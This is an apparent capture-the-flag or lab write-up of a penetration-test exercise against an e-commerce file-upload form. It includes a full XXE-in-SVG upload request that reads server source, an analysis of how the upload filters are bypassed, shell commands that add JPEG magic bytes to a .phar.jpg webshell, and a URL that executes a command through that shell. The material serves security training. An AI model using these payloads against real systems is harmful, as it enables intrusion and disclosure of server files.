sYou are contracted to perform a penetration test for a company's e-commerce web application. The web application is in its early stages, so you will only be testing any file upload forms you can find.

Try to utilize what you learned in this module to understand how the upload form works and how to bypass various validations in place (if any) to gain remote code execution on the back-end server.

# Solution
```
Two Paths I observed
action="/contact/submit.php
/contact/upload.php
```

```
function checkFile(File) {
  var file = File.files[0];
  var filename = file.name;
  var extension = filename.split('.').pop();

  if (extension !== 'jpg' && extension !== 'jpeg' && extension !== 'png') {
    $('#upload_message').text("Only images are allowed");
    File.form.reset();
  } else {
    $("#inputGroupFile01").text(filename);
  }
}
```
I see this code in /contact/script.js
This seems like client side verification which we can easily bypass. It is only checking for the extension at the end meaning jpeg, jpg, png are allowed only.



So Now I know that .jpg is allowed but before that I need to fuzz for php files like
shell.FUZZ.jpg
![[Pasted image 20261202055142.png]]
Shell.phar.jpg gives me only images are allowed instead of extension error so that means our extension is bypassed already.

Now images is allowed can either be bypassed with the Content-Type or MIME-Type:

Upon checking I saw that only 
image/jpg
image/jpeg
image/png
image/pwg-raster
image/svg+xml

are accepted normally.


```
POST /contact/upload.php HTTP/1.1
Host: 154.57.164.68:32759
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://154.57.164.68:32759/contact/
X-Requested-With: XMLHttpRequest
Content-Type: multipart/form-data; boundary=----geckoformboundaryb997c3dba54416e6cc3478db946c9db1
Content-Length: 374
Origin: http://154.57.164.68:32759
DNT: 1
Connection: keep-alive
Priority: u=0

------geckoformboundaryb997c3dba54416e6cc3478db946c9db1
Content-Disposition: form-data; name="uploadFile"; filename="abc.jpg"
Content-Type: image/svg+xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=upload.php"> ]>
<svg>&xxe;</svg>
------geckoformboundaryb997c3dba54416e6cc3478db946c9db1--
```

This worked and I am able to read the files

```
<?php
require_once('./common-functions.php');

// uploaded files directory
$target_dir = "./user_feedback_submissions/";

// rename before storing
$fileName = date('ymd') . '_' . basename($_FILES["uploadFile"]["name"]);
$target_file = $target_dir . $fileName;

// get content headers
$contentType = $_FILES['uploadFile']['type'];
$MIMEtype = mime_content_type($_FILES['uploadFile']['tmp_name']);

// blacklist test
if (preg_match('/.+\.ph(p|ps|tml)/', $fileName)) {
    echo "Extension not allowed";
    die();
}

// whitelist test
if (!preg_match('/^.+\.[a-z]{2,3}g$/', $fileName)) {
    echo "Only images are allowed";
    die();
}

// type test
foreach (array($contentType, $MIMEtype) as $type) {
    if (!preg_match('/image\/[a-z]{2,3}g/', $type)) {
        echo "Only images are allowed";
        die();
    }
}

// size test
if ($_FILES["uploadFile"]["size"] > 500000) {
    echo "File too large";
    die();
}

if (move_uploaded_file($_FILES["uploadFile"]["tmp_name"], $target_file)) {
    displayHTMLImage($target_file);
} else {
    echo "File failed to upload";
}

```

This was upload.php and there are certain functions in it which are useable for me.
Upload Directory = /user_feedback_submissions/

basename() = Extracts the filename from a path, removing directory components. then it adds date ymd format
then 
```
./user_feedback_submissions/261202_photo.jpg
```


#### Blacklist
|Part|Meaning|
|---|---|
|`.`|Any character|
|`+`|One or more times|
|`\.`|A literal dot|
|`ph`|The characters `ph`|
|`(p\\|ps\\|tml)`|One of these alternatives: p, ps, tml|
Meanning 
So .php, phps, phtml not allowed.

#### Whitelist
So it allows:

```
.jpg
.jpeg
.png
```

It rejects:

```
.php
.phar
.gif
.webp
```

So Now I can design my shell accordingly




http://154.57.164.83:40601/contact/user_feedback_submissions/261202_abc.jpg

Uploading normal file path.


Then I had 

```
echo 'phpshell' >> shell.jpg
echo -n -e '\xFF\xD8' > magic_jpg
cat magic_jpg shell.jpg> shell.phar.jpg
```
# ALWAYS TRY TO MAKE FILES THRU SHELL ESPECIALLY IF YOU'RE ADDING THE MAGIC BYTES.
http://154.57.164.83:40601/contact/user_feedback_submissions/261202_shell.phar.jpg?cmd=cat%20/flag_2b8f1d2da162d8c44b3696a1dd8a91c9.txt

